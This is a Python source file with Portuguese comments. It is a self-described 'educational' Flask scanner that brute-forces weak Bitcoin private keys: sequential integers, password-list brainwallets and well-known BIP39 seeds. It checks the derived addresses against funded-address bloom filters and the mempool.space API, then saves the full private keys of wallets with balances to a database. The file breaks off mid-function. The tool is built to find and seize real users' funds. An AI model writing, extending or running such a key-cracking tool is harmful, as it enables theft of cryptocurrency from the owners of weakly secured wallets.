#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
painel_weak.py - Scanner de chaves Bitcoin de geracao fraca (educacional)
Roda em paralelo ao scanner principal na porta 2391.

Testa chaves geradas de formas fracas e previsiveis:
  - Chaves sequenciais (1, 2, 3, ...)
  - Brainwallets (SHA256 de palavras e frases comuns)
  - Padroes conhecidos (bytes repetidos, timestamps, potencias de 2)

Uso:
    pip install flask coincurve requests bip-utils
    python painel_weak.py
    Abra http://localhost:2391 no navegador.
"""

import sys, os, time, hashlib, hmac, json, threading, queue, struct, sqlite3
import multiprocessing as mp
from flask import Flask, Response, render_template_string, jsonify, request, redirect, session
import coincurve
import requests as http_req

PORT = int(os.environ.get("WEAK_PANEL_PORT", "2391"))
PAUSA_SEG = 120
# Quantos PROCESSOS geram seeds em paralelo (CPU-bound: cada um usa um nucleo,
# escapando do GIL do Python). 0/1 = so threads (sem multiprocessing).
GEN_PROCS = int(os.environ.get("WEAK_GEN_PROCS", "4"))
# Prioridade (nice) dos processos geradores: >0 = prioridade baixa, cedem CPU
# aos servicos de producao. Permite usar mais nucleos sem travar os outros.
GEN_NICE = int(os.environ.get("WEAK_GEN_NICE", "12"))
# Quantas threads de API checam historico em paralelo (I/O-bound, nao pesa CPU).
HIST_WORKERS = int(os.environ.get("WEAK_HIST_WORKERS", "4"))
SECP256K1_ORDER = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141

_DIR = os.path.dirname(os.path.abspath(__file__))
BLOOM_FILE = os.environ.get("WEAK_BLOOM_FILE", os.path.join(_DIR, "funded_p2wpkh.bloom"))
ATIVIDADE_BLOOM_FILE = os.environ.get("WEAK_ATIVIDADE_BLOOM_FILE", os.path.join(_DIR, "recent_activity.bloom"))
PROGRESS_FILE = os.path.join(_DIR, "progresso_weak.json")
REGISTRY_FILE = os.path.join(_DIR, "registro_weak.json")
DB_FILE = os.environ.get("WEAK_DB_FILE", os.path.join(_DIR, "seeds.db"))
# Banco separado das seeds VAZIAS (de padrao, sem saldo/historico) - podem
# receber fundos no futuro, entao ficam guardadas pra re-checar. Limitado.
DB_VAZIAS = os.environ.get("WEAK_DB_VAZIAS", os.path.join(_DIR, "seeds_vazias.db"))
MAX_VAZIAS = int(os.environ.get("WEAK_MAX_VAZIAS", "2000000"))

API_URL = "https://mempool.space/api/address/{}"
API_HEADERS = {"User-Agent": "weak-scanner/1.0"}

# ---- Wordlist BIP39 (para brainwallets de palavras unicas) ----
try:
    import bip_utils as _bu
    _wl_path = os.path.join(os.path.dirname(_bu.__file__), "bip", "bip39", "wordlist", "english.txt")
    with open(_wl_path, encoding="utf-8") as _f:
        BIP39_WORDS = [l.strip() for l in _f if l.strip()]
except Exception:
    BIP39_WORDS = []

# ---- Suporte a derivacao de seed BIP39 (BIP44/49/84) ----
try:
    from bip_utils import (
        Bip39SeedGenerator, Bip39MnemonicValidator, Bip39MnemonicGenerator,
        Bip44, Bip49, Bip84,
        Bip44Coins, Bip49Coins, Bip84Coins, Bip44Changes,
    )
    _BIP39_OK = True
except Exception:
    _BIP39_OK = False

# ---- Seeds BIP39 famosas (publicamente conhecidas, usadas em tutoriais,
# test vectors do spec, posts de blog, ebooks). Essas carteiras foram drenadas
# ha anos; aparecem aqui com historico de transacao. ----
SEEDS_BIP39_FAMOSAS = [
    "abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon about",
    "legal winner thank year wave sausage worth useful legal winner thank yellow",
    "letter advice cage absurd amount doctor acoustic avoid letter advice cage above",
    "zoo zoo zoo zoo zoo zoo zoo zoo zoo zoo zoo wrong",
    "army van defense carry jealous true garbage claim echo media make crunch",
    "cat swing flag economy stadium alone churn speed unique patch report train",
    "all hour make first leader extend hole alien behind guard gospel lava path output census museum junior mass reopen famous sing advance salt reform",
    "scheme spot photo card baby mountain device kick cradle pact join borrow",
    "horn tenant knee talent sponsor spell gate clip pulse soap slush warm silver nephew swap uncle crack brave",
    "panda eyebrow bullet gorilla call smoke muffin taste mesh discover soft ostrich alcohol speed nation flash devote level hobby quick inner drive ghost inside",
    "trust prepare meadow spot wheel visit ghost awesome arctic wife silly uniform",
]

BIP39_DERIVATION_PATHS = [
    ("BIP84 bc1q",  "m/84'/0'/0'/0/0"),
    ("BIP49 3...",  "m/49'/0'/0'/0/0"),
    ("BIP44 1...",  "m/44'/0'/0'/0/0"),
]

def derivar_seed_bip39(frase):
    """Deriva os tres primeiros enderecos (BIP44, BIP49, BIP84) de uma seed BIP39.
    Retorna lista [(nome_padrao, endereco), ...]. Lista vazia se seed invalida."""
    if not _BIP39_OK:
        return []
    try:
        if not Bip39MnemonicValidator().IsValid(frase):
            return []
        seed = Bip39SeedGenerator(frase).Generate()
    except Exception:
        return []

    resultado = []
    try:
        ctx84 = Bip84.FromSeed(seed, Bip84Coins.BITCOIN)
        addr = ctx84.Purpose().Coin().Account(0).Change(Bip44Changes.CHAIN_EXT).AddressIndex(0).PublicKey().ToAddress()
        resultado.append(("BIP84 bc1q", addr))
    except Exception:
        pass
    try:
        ctx49 = Bip49.FromSeed(seed, Bip49Coins.BITCOIN)
        addr = ctx49.Purpose().Coin().Account(0).Change(Bip44Changes.CHAIN_EXT).AddressIndex(0).PublicKey().ToAddress()
        resultado.append(("BIP49 3...", addr))
    except Exception:
        pass
    try:
        ctx44 = Bip44.FromSeed(seed, Bip44Coins.BITCOIN)
        addr = ctx44.Purpose().Coin().Account(0).Change(Bip44Changes.CHAIN_EXT).AddressIndex(0).PublicKey().ToAddress()
        resultado.append(("BIP44 1...", addr))
    except Exception:
        pass
    return resultado

# ---- Frases fracas classicas (historicamente usadas como brainwallets) ----
WEAK_PHRASES = [
    "", "0", "1", "2", "3", "4", "5", "6", "7", "8", "9",
    "a", "b", "c", "d", "e", "password", "123456", "12345678", "qwerty",
    "abc123", "monkey", "master", "dragon", "111111", "baseball",
    "iloveyou", "trustno1", "sunshine", "princess", "football",
    "charlie", "shadow", "michael", "batman", "access", "hello",
    "test", "love", "god", "money", "bitcoin", "satoshi",
    "blockchain", "crypto", "nakamoto", "satoshi nakamoto",
    "correct horse battery staple", "hello world",
    "the quick brown fox", "to be or not to be",
    "in god we trust", "jesus", "jesus christ",
    "letmein", "welcome", "admin", "passw0rd", "1234", "12345",
    "123456789", "1234567890", "pass", "test123", "root", "toor",
    "guest", "brainwallet", "wallet", "key", "private", "secret",
    "password1", "password123", "qwerty123", "abc", "aaa", "aaaa",
    "the times 03/jan/2009 chancellor on brink of second bailout for banks",
    "sephiroth", "hunter2", "123abc", "starwars", "solo",
    "freedom", "whatever", "nicole", "jessica", "pepper",
    "daniel", "andrew", "joshua", "cookie", "soccer",
    "summer", "winter", "spring", "autumn", "fall",
    "january", "february", "march", "april", "may", "june",
    "july", "august", "september", "october", "november", "december",
    "monday", "tuesday", "wednesday", "thursday", "friday",
    "saturday", "sunday", "bitcoin1", "bitcoin123", "btc", "eth",
    "moon", "lambo", "hodl", "god is great", "one love", "no fear",
    "just do it", "think different", "be yourself",
    "0000", "1111", "2222", "3333", "4444", "5555", "6666",
    "7777", "8888", "9999", "0000000000", "1111111111",
    "abcdefghijklmnop", "abcdef", "asdfgh", "zxcvbn",
    "fuckyou", "asshole", "killer", "pepper123",
    "john", "paul", "george", "ringo", "alice", "bob",
    "cat", "dog", "fish", "bird", "love123", "baby",
    "angel", "master123", "james", "robert", "david",
]


# ======================= HASH E ENDERECOS (SEM DEPENDER DE bip_utils) =======================

def _ripemd160_pure(data):
    """RIPEMD-160 em Python puro (fallback quando hashlib nao suporta)."""
    _f = [lambda x,y,z: x^y^z,
          lambda x,y,z: (x&y)|(~x&z),
          lambda x,y,z: (x|~y)^z,
          lambda x,y,z: (x&z)|(y&~z),
          lambda x,y,z: x^(y|~z)]
    _K  = [0x00000000, 0x5A827999, 0x6ED9EBA1, 0x8F1BBCDC, 0xA953FD4E]
    _KK = [0x50A28BE6, 0x5C4DD124, 0x6D703EF3, 0x7A6D76E9, 0x00000000]
    _R  = [0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,
           7,4,13,1,10,6,15,3,12,0,9,5,2,14,11,8,
           3,10,14,4,9,15,8,1,2,7,0,6,13,11,5,12,
           1,9,11,10,0,8,12,4,13,3,7,15,14,5,6,2,
           4,0,5,9,7,12,2,10,14,1,3,8,11,6,15,13]
    _RR = [5,14,7,0,9,2,11,4,13,6,15,8,1,10,3,12,
           6,11,3,7,0,13,5,10,14,15,8,12,4,9,1,2,
           15,5,1,3,7,14,6,9,11,8,12,2,10,0,4,13,
           8,6,4,1,3,11,15,0,5,12,2,13,9,7,10,14,
           12,15,10,4,1,5,8,7,6,2,13,14,0,3,9,11]
    _S  = [11,14,15,12,5,8,7,9,11,13,14,15,6,7,9,8,
           7,6,8,13,11,9,7,15,7,12,15,9,11,7,13,12,
           11,13,6,7,14,9,13,15,14,8,13,6,5,12,7,5,
           11,12,14,15,14,15,9,8,9,14,5,6,8,6,5,12,
           9,15,5,11,6,8,13,12,5,12,13,14,11,8,5,6]
    _SS = [8,9,9,11,13,15,15,5,7,7,8,11,14,14,12,6,
           9,13,15,7,12,8,9,11,7,7,12,7,6,15,13,11,
           9,7,15,11,8,6,6,14,12,13,5,14,13,13,7,5,
           15,5,8,11,14,14,6,14,6,9,12,9,12,5,15,8,
           8,5,12,9,12,5,14,6,8,13,6,5,15,13,11,11]
    M = 0xFFFFFFFF
    def _rol(x, n):
        return ((x << n) | (x >> (32 - n))) & M
    ml = len(data) * 8
    n = len(data)
    data += b'\x80'
    data += b'\x00' * ((55 - n) % 64)
    data += struct.pack('<Q', ml)
    h = [0x67452301, 0xEFCDAB89, 0x98BADCFE, 0x10325476, 0xC3D2E1F0]
    for i in range(0, len(data), 64):
        X = list(struct.unpack('<16L', data[i:i+64]))
        al, bl, cl, dl, el = h
        ar, br, cr, dr, er = h
        for j in range(80):
            rnd = j >> 4
            f = _f[rnd](bl, cl, dl) & M
            t = (al + f + X[_R[j]] + _K[rnd]) & M
            t = (_rol(t, _S[j]) + el) & M
            al = el; el = dl; dl = _rol(cl, 10); cl = bl; bl = t
            f = _f[4-rnd](br, cr, dr) & M
            t = (ar + f + X[_RR[j]] + _KK[rnd]) & M
            t = (_rol(t, _SS[j]) + er) & M
            ar = er; er = dr; dr = _rol(cr, 10); cr = br; br = t
        t = (h[1] + cl + dr) & M
        h[1] = (h[2] + dl + er) & M
        h[2] = (h[3] + el + ar) & M
        h[3] = (h[4] + al + br) & M
        h[4] = (h[0] + bl + cr) & M
        h[0] = t
    return struct.pack('<5L', *h)

_USE_HASHLIB_RIPEMD = True
try:
    hashlib.new("ripemd160", b"test", usedforsecurity=False)
except Exception:
    try:
        hashlib.new("ripemd160", b"test")
    except Exception:
        _USE_HASHLIB_RIPEMD = False

# Quando o OpenSSL 3 bloqueia o ripemd160 do hashlib (Ubuntu 22.04), usa o
# RIPEMD160 em C do pycryptodome (9x mais rapido que o puro). Fallback pro puro
# se nem isso existir. Todas as 3 producoes sao identicas (mesmo algoritmo).
_PYCRYPTO_RIPEMD = None
if not _USE_HASHLIB_RIPEMD:
    try:
        from Crypto.Hash import RIPEMD160 as _PYCRYPTO_RIPEMD
    except Exception:
        _PYCRYPTO_RIPEMD = None

def _hash160(data):
    sha = hashlib.sha256(data).digest()
    if _USE_HASHLIB_RIPEMD:
        try:
            return hashlib.new("ripemd160", sha, usedforsecurity=False).digest()
        except TypeError:
            return hashlib.new("ripemd160", sha).digest()
    if _PYCRYPTO_RIPEMD is not None:
        return _PYCRYPTO_RIPEMD.new(sha).digest()
    return _ripemd160_pure(sha)


# ---- Bech32 (BIP173) ----
_BECH32_CHARS = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"

def _bech32_polymod(values):
    GEN = [0x3b6a57b2, 0x26508e6d, 0x1ea119fa, 0x3d4233dd, 0x2a1462b3]
    chk = 1
    for v in values:
        b = chk >> 25
        chk = ((chk & 0x1ffffff) << 5) ^ v
        for i in range(5):
            chk ^= GEN[i] if ((b >> i) & 1) else 0
    return chk

def _bech32_hrp_expand(hrp):
    return [ord(c) >> 5 for c in hrp] + [0] + [ord(c) & 31 for c in hrp]

def _convertbits(data, frombits, tobits, pad=True):
    acc = 0
    bits = 0
    ret = []
    maxv = (1 << tobits) - 1
    for v in data:
        acc = (acc << frombits) | v
        bits += frombits
        while bits >= tobits:
            bits -= tobits
            ret.append((acc >> bits) & maxv)
    if pad and bits:
        ret.append((acc << (tobits - bits)) & maxv)
    return ret

def _bech32_encode(hrp, witver, witprog):
    data = [witver] + _convertbits(witprog, 8, 5)
    vals = _bech32_hrp_expand(hrp) + data
    polymod = _bech32_polymod(vals + [0, 0, 0, 0, 0, 0]) ^ 1
    checksum = [(polymod >> 5 * (5 - i)) & 31 for i in range(6)]
    return hrp + "1" + "".join(_BECH32_CHARS[d] for d in data + checksum)


# ---- Base58Check (para P2PKH) ----
_B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"

def _base58check(version_byte, payload):
    data = version_byte + payload
    checksum = hashlib.sha256(hashlib.sha256(data).digest()).digest()[:4]
    full = data + checksum
    n = int.from_bytes(full, "big")
    result = ""
    while n > 0:
        n, r = divmod(n, 58)
        result = _B58[r] + result
    for byte in full:
        if byte == 0:
            result = "1" + result
        else:
            break
    return result


def privkey_to_addrs(priv_bytes):
    """32 bytes -> (bc1q_addr, p2pkh_comp_addr, hash160_20bytes) ou (None,None,None)."""
    try:
        n = int.from_bytes(priv_bytes, "big")
        if n < 1 or n >= SECP256K1_ORDER:
            return None, None, None
        pub = coincurve.PublicKey.from_secret(priv_bytes)
        pub_comp = pub.format(compressed=True)
        h160 = _hash160(pub_comp)
        bc1q = _bech32_encode("bc", 0, h160)
        p2pkh = _base58check(b"\x00", h160)
        return bc1q, p2pkh, h160
    except Exception:
        return None, None, None


# ======================= FILTRO BLOOM =======================
# _BLOOM         = saldo atual (UTXO set do no) - indexado por hash160.
# _BLOOM_ATIV    = atividade dos ultimos ~6 meses (blocos que o no podado tem)
#                  - indexado por sha256(endereco em texto). Gerado por
#                  gerar_bloom_atividade.py. Permite checar HISTORICO RECENTE
#                  100% local, sem API.
_BLOOM = None
_BLOOM_ATIV = None

def _carregar_bloom_arquivo(caminho):
    with open(caminho, "rb") as f:
        if f.read(4) != b"BLM1":
            return None, 0
        M, K, N = struct.unpack("<QiQ", f.read(20))
        bits = f.read()
    return (M, K, bits), N

def carregar_bloom():
    global _BLOOM
    try:
        _BLOOM, N = _carregar_bloom_arquivo(BLOOM_FILE)
        if _BLOOM is not None:
            print("Filtro saldo carregado: %d enderecos P2WPKH" % N, flush=True)
    except Exception:
        _BLOOM = None

def carregar_bloom_atividade():
    global _BLOOM_ATIV
    try:
        _BLOOM_ATIV, N = _carregar_bloom_arquivo(ATIVIDADE_BLOOM_FILE)
        if _BLOOM_ATIV is not None:
            print("Filtro atividade recente carregado: %d enderecos (~6 meses)" % N, flush=True)
    except Exception:
        _BLOOM_ATIV = None

def _bloom_contem(bloom, key):
    if bloom is None:
        return False
    M, K, bits = bloom
    d = hashlib.sha256(key).digest()
    h1 = int.from_bytes(d[0:8], "little")
    h2 = int.from_bytes(d[8:16], "little") | 1
    for i in range(K):
        idx = (h1 + i * h2) % M
        if not ((bits[idx >> 3] >> (idx & 7)) & 1):
            return False
    return True

def bloom_tem(h20):
    return _bloom_contem(_BLOOM, h20)

def bloom_atividade_tem(endereco):
    """True se o endereco (string) teve transacao nos ~6 meses que o no guarda."""
    return _bloom_contem(_BLOOM_ATIV, endereco.encode("utf-8"))


# ======================= API =======================

def check_balance(addr):
    for att in range(3):
        try:
            r = http_req.get(API_URL.format(addr), headers=API_HEADERS, timeout=15)
            if r.status_code == 429:
                time.sleep(2 * (att + 1))
                continue
            r.raise_for_status()
            d = r.json()
            cs = d.get("chain_stats", {})
            ms = d.get("mempool_stats", {})
            funded = cs.get("funded_txo_sum", 0) + ms.get("funded_txo_sum", 0)
            spent = cs.get("spent_txo_sum", 0) + ms.get("spent_txo_sum", 0)
            ntx = cs.get("tx_count", 0) + ms.get("tx_count", 0)
            return funded - spent, funded, ntx
        except Exception:
            time.sleep(1.5 * (att + 1))
    return None, 0, 0


def check_ultima_tx(addr):
    """Retorna o timestamp (Unix) da transacao mais recente do endereco, via API.
    0 se nao conseguir. Usado pra ordenar por 'data de transacao'."""
    url = "https://mempool.space/api/address/{}/txs".format(addr)
    for att in range(2):
        try:
            r = http_req.get(url, headers=API_HEADERS, timeout=15)
            if r.status_code == 429:
                time.sleep(2 * (att + 1))
                continue
            r.raise_for_status()
            txs = r.json()
            if not txs:
                return 0
            # a lista vem da mais recente pra mais antiga; pega block_time da 1a
            for tx in txs:
                bt = tx.get("status", {}).get("block_time")
                if bt:
                    return int(bt)
            return 0
        except Exception:
            time.sleep(1.0 * (att + 1))
    return 0


# ======================= ESTADO E PUB/SUB =======================

state = {
    "running": False, "testadas": 0,
    "sequenciais": 0, "brainwallets": 0, "padroes": 0,
    "com_saldo": 0, "com_historico": 0, "velocidade": 0,
    "run_id": 0, "pausar_ate": 0, "parado_manual": False,
    "seq_pos": 1, "brain_pos": 0, "pat_ts": 1230940800,
    "famosas_checadas": 0,
    "seeds_geradas": 0, "seed_scan_pos": 0, "seed_hist_pos": 0,
}
_subscribers = []
_subs_lock = threading.Lock()
_worker_lock = threading.Lock()
_reg_lock = threading.Lock()
_vazias_lock = threading.Lock()
_vazias_cheio = False   # True quando atingiu MAX_VAZIAS (para de salvar)
_vazias_n = None        # contador em memoria (evita COUNT(*) por insert)
_vazias_con = None      # conexao persistente de escrita (reusada)
_vazias_desde_commit = 0  # commits em lote (nao faz fsync a cada seed)

def emit(etype, data):
    msg = {"type": etype, "data": data}
    with _subs_lock:
        alvos = list(_subscribers)
    for q in alvos:
        try:
            q.put_nowait(msg)
        except queue.Full:
            pass


# ======================= REGISTRO PERMANENTE (SQLite) =======================

def _db_init():
    try:
        con = sqlite3.connect(DB_FILE, timeout=30)
        con.execute("PRAGMA journal_mode=WAL")
        con.execute("""CREATE TABLE IF NOT EXISTS seeds (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            chave_id TEXT UNIQUE,
            tipo TEXT, categoria TEXT, seed_frase TEXT,
            path_derivacao TEXT, endereco_checado TEXT,
            endereco_bc1q TEXT, endereco_p2pkh TEXT, chave_hex TEXT,
            saldo_sats INTEGER DEFAULT 0, recebido_sats INTEGER DEFAULT 0,
            txs INTEGER DEFAULT 0, verificado_em TEXT, criado_em REAL,
            ultima_tx INTEGER DEFAULT 0
        )""")
        # migracao: adiciona ultima_tx se a tabela e antiga
        cols = [r[1] for r in con.execute("PRAGMA table_info(seeds)").fetchall()]
        if "ultima_tx" not in cols:
            con.execute("ALTER TABLE seeds ADD COLUMN ultima_tx INTEGER DEFAULT 0")
        con.execute("CREATE INDEX IF NOT EXISTS idx_saldo ON seeds(saldo_sats)")
        con.execute("CREATE INDEX IF NOT EXISTS idx_recebido ON seeds(recebido_sats)")
        con.execute("CREATE INDEX IF NOT EXISTS idx_ultimatx ON seeds(ultima_tx)")
        con.commit()
        con.close()
    except Exception as e:
        print("DB init erro:", e, flush=True)
    _db_vazias_init()


def _db_vazias_init():
    global _vazias_cheio, _vazias_n
    try:
        con = sqlite3.connect(DB_VAZIAS, timeout=30)
        con.execute("PRAGMA journal_mode=WAL")
        con.execute("""CREATE TABLE IF NOT EXISTS vazias (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            seed_frase TEXT UNIQUE, origem TEXT,
            endereco_bc1q TEXT, criado_em REAL
        )""")
        con.commit()
        n = con.execute("SELECT COUNT(*) FROM vazias").fetchone()[0]
        con.close()
        _vazias_n = n                      # UMA contagem so, na inicializacao
        _vazias_cheio = n >= MAX_VAZIAS
    except Exception as e:
        print("DB vazias init erro:", e, flush=True)


def salvar_vazia(frase, origem, endereco):
    """Guarda uma seed de PADRAO sem saldo/historico no banco separado, pra
    re-checar no futuro. Para de salvar ao atingir MAX_VAZIAS (nao enche o
    disco). INSERT OR IGNORE: nao duplica a mesma frase.

    Rapido: conexao persistente reusada, contador em memoria (sem COUNT(*) por
    insert, que varria a tabela inteira a cada seed) e commit em lote com
    synchronous=NORMAL (sem fsync a cada seed)."""
    global _vazias_cheio, _vazias_con, _vazias_n, _vazias_desde_commit
    if _vazias_cheio:
        return
    with _vazias_lock:
        try:
            if _vazias_con is None:
                _vazias_con = sqlite3.connect(DB_VAZIAS, timeout=30,
                                              check_same_thread=False)
                _vazias_con.execute("PRAGMA journal_mode=WAL")
                _vazias_con.execute("PRAGMA synchronous=NORMAL")
            if _vazias_n is None:
                _vazias_n = _vazias_con.execute(
                    "SELECT COUNT(*) FROM vazias").fetchone()[0]
            cur = _vazias_con.execute(
                "INSERT OR IGNORE INTO vazias (seed_frase, origem, endereco_bc1q, criado_em) VALUES (?,?,?,?)",
                (frase, origem, endereco, time.time()))
            if cur.rowcount > 0:          # so conta/insere quando nao e duplicata
                _vazias_n += 1
                _vazias_desde_commit += 1
                if _vazias_desde_commit >= 200:
                    _vazias_con.commit()
                    _vazias_desde_commit = 0
                if _vazias_n >= MAX_VAZIAS:
                    _vazias_con.commit()
                    _vazias_cheio = True
        except Exception:
            pass


def contar_vazias():
    try:
        con = sqlite3.connect(DB_VAZIAS, timeout=30)
        n = con.execute("SELECT COUNT(*) FROM vazias").fetchone()[0]
        con.close()
        return n
    except Exception:
        return 0


def listar_vazias(busca="", offset=0, limite=50):
    busca = (busca or "").strip()
    where, params = "", []
    if busca:
        where = "WHERE seed_frase LIKE ? OR endereco_bc1q LIKE ?"
        params = ["%" + busca + "%", "%" + busca + "%"]
    try:
        con = sqlite3.connect(DB_VAZIAS, timeout=30)
        con.row_factory = sqlite3.Row
        total = con.execute("SELECT COUNT(*) FROM vazias " + where, params).fetchone()[0]
        rows = con.execute(
            "SELECT * FROM vazias " + where + " ORDER BY id DESC LIMIT ? OFFSET ?",
            params + [int(limite), int(offset)]).fetchall()
        con.close()
        return [dict(r) for r in rows], total
    except Exception:
        return [], 0


def salvar_registro(chave_id, registro):
    """Grava UMA seed no SQLite (INSERT OR REPLACE por chave_id). Escala pra
    milhares/milhoes sem reler o arquivo inteiro, ao contrario do JSON."""
    with _reg_lock:
        try:
            con = sqlite3.connect(DB_FILE, timeout=30)
            con.execute("""INSERT OR REPLACE INTO seeds
                (chave_id, tipo, categoria, seed_frase, path_derivacao,
                 endereco_checado, endereco_bc1q, endereco_p2pkh, chave_hex,
                 saldo_sats, recebido_sats, txs, verificado_em, criado_em, ultima_tx)
                VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)""", (
                chave_id,
                registro.get("tipo", ""),
                registro.get("categoria", ""),
                registro.get("seed_frase", ""),
                registro.get("path_derivacao", ""),
                registro.get("endereco_checado", ""),
                registro.get("endereco_bc1q", ""),
                registro.get("endereco_p2pkh", ""),
                registro.get("chave_hex", ""),
                int(registro.get("saldo_sats", 0) or 0),
                int(registro.get("recebido_sats", 0) or 0),
                int(registro.get("txs", 0) or 0),
                registro.get("verificado_em", ""),
                time.time(),
                int(registro.get("ultima_tx", 0) or 0),
            ))
            con.commit()
            con.close()
        except Exception as e:
            print("DB salvar erro:", e, flush=True)


def contar_registros():
    """(com_saldo, com_historico) direto no banco - rapido, sem ler tudo."""
    try:
        con = sqlite3.connect(DB_FILE, timeout=30)
        cs = con.execute("SELECT COUNT(*) FROM seeds WHERE saldo_sats > 0").fetchone()[0]
        ch = con.execute("SELECT COUNT(*) FROM seeds WHERE saldo_sats = 0").fetchone()[0]
        con.close()
        return cs, ch
    except Exception:
        return 0, 0


def listar_registros(limite=500):
    """Retorna (com_saldo, com_historico), cada um ORDENADO POR MAIS RECENTE
    no topo (id DESC). Limita pra nao pesar a resposta."""
    try:
        con = sqlite3.connect(DB_FILE, timeout=30)
        con.row_factory = sqlite3.Row
        saldo = con.execute(
            "SELECT * FROM seeds WHERE saldo_sats > 0 ORDER BY id DESC LIMIT ?",
            (limite,)).fetchall()
        hist = con.execute(
            "SELECT * FROM seeds WHERE saldo_sats = 0 ORDER BY id DESC LIMIT ?",
            (limite,)).fetchall()
        con.close()
        return [dict(r) for r in saldo], [dict(r) for r in hist]
    except Exception:
        return [], []


def remover_registro_db(rid_db):
    with _reg_lock:
        try:
            con = sqlite3.connect(DB_FILE, timeout=30)
            con.execute("DELETE FROM seeds WHERE id = ? OR chave_id = ?",
                        (rid_db, rid_db))
            con.commit()
            con.close()
        except Exception:
            pass


_ORDENS = {
    "sats_desc":  "recebido_sats DESC, saldo_sats DESC, id DESC",
    "sats_asc":   "recebido_sats ASC, saldo_sats ASC, id DESC",
    "recente":    "id DESC",
    "antigo":     "id ASC",
    "tx_recente": "ultima_tx DESC, id DESC",
    "tx_antigo":  "CASE WHEN ultima_tx = 0 THEN 1 ELSE 0 END, ultima_tx ASC, id DESC",
}

def buscar_seeds(ordem="recente", filtro="todos", busca="", offset=0, limite=50):
    """Lista paginada pro dashboard: ordena, filtra (todos/com_saldo/sem_saldo)
    e busca texto (na seed ou endereco). Retorna (linhas, total)."""
    order_sql = _ORDENS.get(ordem, _ORDENS["recente"])
    where = []
    params = []
    if filtro == "com_saldo":
        where.append("saldo_sats > 0")
    elif filtro == "sem_saldo":
        where.append("saldo_sats = 0")
    busca = (busca or "").strip()
    if busca:
        where.append("(seed_frase LIKE ? OR endereco_checado LIKE ? OR endereco_bc1q LIKE ? OR endereco_p2pkh LIKE ?)")
        like = "%" + busca + "%"
        params += [like, like, like, like]
    where_sql = ("WHERE " + " AND ".join(where)) if where else ""
    try:
        con = sqlite3.connect(DB_FILE, timeout=30)
        con.row_factory = sqlite3.Row
        total = con.execute("SELECT COUNT(*) FROM seeds " + where_sql, params).fetchone()[0]
        rows = con.execute(
            "SELECT * FROM seeds " + where_sql + " ORDER BY " + order_sql + " LIMIT ? OFFSET ?",
            params + [int(limite), int(offset)]).fetchall()
        con.close()
        return [dict(r) for r in rows], total
    except Exception as e:
        print("DB buscar erro:", e, flush=True)
        return [], 0


# ======================= PROGRESSO =======================

def load_progress():
    try:
        with open(PROGRESS_FILE, encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {}

def save_progress():
    try:
        with open(PROGRESS_FILE, "w", encoding="utf-8") as f:
            json.dump({
                "testadas": state["testadas"],
                "sequenciais": state["sequenciais"],
                "brainwallets": state["brainwallets"],
                "padroes": state["padroes"],
                "com_saldo": state["com_saldo"],
                "seq_pos": state["seq_pos"],
                "brain_pos": state.get("brain_pos", 0),
                "pat_ts": state.get("pat_ts", 1230940800),
                "seeds_geradas": state.get("seeds_geradas", 0),
                "seed_scan_pos": state.get("seed_scan_pos", 0),
                "seed_hist_pos": state.get("seed_hist_pos", 0),
                "parado_manual": state.get("parado_manual", False),
            }, f)
    except Exception:
        pass


# ======================= WORKERS =======================

def _confirma_e_emite(cat, label, priv_bytes, bc1q, p2pkh, endereco_checado=None, motivo="bloom"):
    """motivo='bloom' (hit do filtro bloom) ou 'famosa' (checagem proativa)."""
    priv_hex = priv_bytes.hex()
    alvo = endereco_checado if endereco_checado else bc1q
    saldo, recebido, ntx = check_balance(alvo)

    if saldo is None:
        saldo = 0

    tem_historico = (ntx and ntx > 0) or (recebido and recebido > 0)

    if motivo == "bloom" or saldo > 0 or tem_historico:
        emit("check", {
            "cat": cat, "label": label,
            "bc1q": bc1q, "p2pkh": p2pkh,
            "saldo": saldo, "recv": recebido, "txs": ntx,
            "hex": priv_hex[:20] + "...",
            "bloom": motivo == "bloom",
            "motivo": motivo,
            "endereco_checado": alvo,
        })

    if saldo > 0:
        registro = {
            "tipo": "com_saldo",
            "categoria": cat, "entrada": label,
            "chave_hex": priv_hex,
            "endereco_bc1q": bc1q, "endereco_p2pkh": p2pkh,
            "endereco_checado": alvo,
            "saldo_sats": saldo, "saldo_btc": saldo / 1e8,
            "recebido_sats": recebido, "recebido_btc": recebido / 1e8,
            "txs": ntx,
            "verificado_em": time.strftime("%Y-%m-%d %H:%M:%S"),
        }
        salvar_registro(priv_hex[:32] + "_" + alvo[:12], registro)
        state["com_saldo"] += 1
        emit("found", {
            "cat": cat, "label": label,
            "bc1q": bc1q, "p2pkh": p2pkh,
            "saldo": saldo, "recv": recebido, "txs": ntx,
            "hex": priv_hex,
            "endereco_checado": alvo,
        })
        return

    if tem_historico:
        registro = {
            "tipo": "com_historico",
            "categoria": cat, "entrada": label,
            "chave_hex": priv_hex,
            "endereco_bc1q": bc1q, "endereco_p2pkh": p2pkh,
            "endereco_checado": alvo,
            "saldo_sats": 0, "saldo_btc": 0.0,
            "recebido_sats": recebido or 0,
            "recebido_btc": (recebido or 0) / 1e8,
            "txs": ntx or 0,
            "verificado_em": time.strftime("%Y-%m-%d %H:%M:%S"),
        }
        salvar_registro("hist_" + priv_hex[:28] + "_" + alvo[:12], registro)
        state["com_historico"] = state.get("com_historico", 0) + 1
        emit("historico", {
            "cat": cat, "label": label,
            "bc1q": bc1q, "p2pkh": p2pkh,
            "endereco_checado": alvo,
            "recv": recebido or 0, "txs": ntx or 0,
            "hex": priv_hex,
        })


def sequential_worker(rid):
    n = state.get("seq_pos", 1)
    t_last = 0
    while state["running"] and state["run_id"] == rid:
        priv_bytes = n.to_bytes(32, "big")
        bc1q, p2pkh, h160 = privkey_to_addrs(priv_bytes)
        if bc1q is not None:
            state["testadas"] += 1
            state["sequenciais"] += 1
            if _BLOOM is not None and bloom_tem(h160):
                _confirma_e_emite("Sequencial", str(n), priv_bytes, bc1q, p2pkh)
            else:
                agora = time.perf_counter()
                if agora - t_last > 0.12:
                    t_last = agora
                    emit("check", {
                        "cat": "Sequencial", "label": str(n),
